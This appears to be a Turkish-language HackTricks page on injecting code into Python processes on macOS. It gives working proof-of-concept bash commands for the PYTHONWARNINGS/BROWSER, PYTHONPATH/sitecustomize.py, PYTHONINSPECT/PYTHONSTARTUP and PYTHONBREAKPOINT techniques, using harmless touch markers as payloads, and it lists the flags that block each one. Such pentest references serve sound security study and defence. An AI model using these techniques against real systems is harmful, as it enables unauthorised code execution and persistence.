# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOS Python Uygulama Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>`PYTHONWARNINGS` ve `BROWSER` ortam değişkenleri aracılığıyla

Bir saldırgan Python sürecinin ortamını denetleyebiliyorsa, `PYTHONWARNINGS` ve `BROWSER` değişkenlerinin birlikte kullanılması, hazırlanmış bir uyarı seçeneği işlenirken Python `antigravity` modülünü içe aktardığında komut yürütülmesini tetikleyebilir. Bu teknik, `antigravity` modülünün Python'ın `webbrowser` modülüyle bir URL açmasına dayanır; bu modül `BROWSER` ortam değişkenini kullanır.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>`PYTHONPATH` ve `sitecustomize.py` aracılığıyla

Normal başlangıç sırasında Python'ın `site` modülü, siteye özgü yolları ekler ve ardından `sitecustomize` adlı bir modülü içe aktarmayı dener. Saldırganın okuyabildiği bir dizini `PYTHONPATH` değişkeninde ilk sıraya yerleştirerek, sürecin ortamını denetleyen bir saldırgan Python'ın hedef betikten önce bir yükü içe aktarmasını sağlayabilir. `-S` bayrağı otomatik `site` başlatmasını devre dışı bırakırken, yalıtılmış kip (`-I`) `PYTHONPATH` değişkenini yok sayar ve `-s` ile `-E` seçeneklerini etkinleştirir.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Miras alınan bir `PYTHONPATH` yerine yazılabilir bir kullanıcı site dizini üzerinden kalıcılık sağlama hakkında bilgi için [Python `.pth`, `.start` ve `usercustomize` başlangıç dosyaları](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize) sayfasına bakın.

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Bir betikten sonra `PYTHONINSPECT` ve `PYTHONSTARTUP` aracılığıyla

CPython 3.13 ve sonraki sürümlerde, `PYTHONINSPECT=1` ile başlatılan bir betik tamamlandığında etkileşimli oturuma geçer. Standart girdi bir terminalse ve PyREPL kullanılabiliyorsa, bu oturum hedef betikten **sonra** ve istemden önce `PYTHONSTARTUP` ile belirtilen dosyayı yürütür. Dolayısıyla hem miras alınan değişkenleri hem de okunabilir bir başlangıç dosyasını denetleyen bir saldırgan, hedef sürecin betiğini değiştirmeden kod çalıştırabilir. Bu, betik sonrası bir tetikleyicidir; normal bir başlangıç kancası değildir.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Bu zincir, eski CPython sürümlerinde, standart girdi terminal olmadığında veya `PYTHON_BASIC_REPL` temel REPL'i zorladığında başlangıç dosyasını çalıştırmaz. `-E` ve `-I`, `PYTHON*` değişkenlerini yok sayar. Bu yönteme güvenmeden önce kullanılan yorumlayıcıyı ve terminal bağlamını doğrulayın.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>`PYTHONBREAKPOINT` aracılığıyla

Python 3.7'den itibaren (PEP 553), yerleşik `breakpoint()` işlevi `sys.breakpointhook`'un işaret ettiği şeyi içe aktarır ve çağırır; bu hedef **`PYTHONBREAKPOINT`** ortam değişkeninden (`package.module.callable`) alınır. Adı belirtilen modülün içe aktarılması ve çağrılabilir nesnenin çağrılması, hata ayıklayıcı normalde görünmeden önce gerçekleşir. Bu nedenle, `breakpoint()` noktasına ulaşan bir sürecin ortamını denetleyen saldırgan (bakım/hata ayıklama betiklerinde sık görülür; ve bazen üretim yollarında da bırakılır) kod yürütme olanağı elde eder.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

`PYTHONWARNINGS`/`PYTHONPATH` yöntemlerinden farklı olarak bu yöntemde hedefin gerçekten bir `breakpoint()` çağrısına ulaşması gerekir; ancak yöntem, adı belirtilen modülün yalnızca **içe aktarma yan etkileriyle** de çalışır (içe aktarılabilir herhangi bir modülü belirtin — örneğin `PYTHONPATH` içinde ilk sıraya yerleştirilen ve üst düzey kod çalıştıran bir modülü). `PYTHONBREAKPOINT=0` ayarı kancayı tamamen devre dışı bırakır.



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Ortam Değişkenleriyle Saldırılar - elttam](https://www.elttam.com/blog/env/)
- [2] [site — Site’a özgü yapılandırma kancası](https://docs.python.org/3/library/site.html)
- [3] [Python komut satırı ve ortamı](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — Yerleşik breakpoint() ve PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython yorumlayıcısı REPL yönlendirmesi (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL başlangıç dosyasının yürütülmesi (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
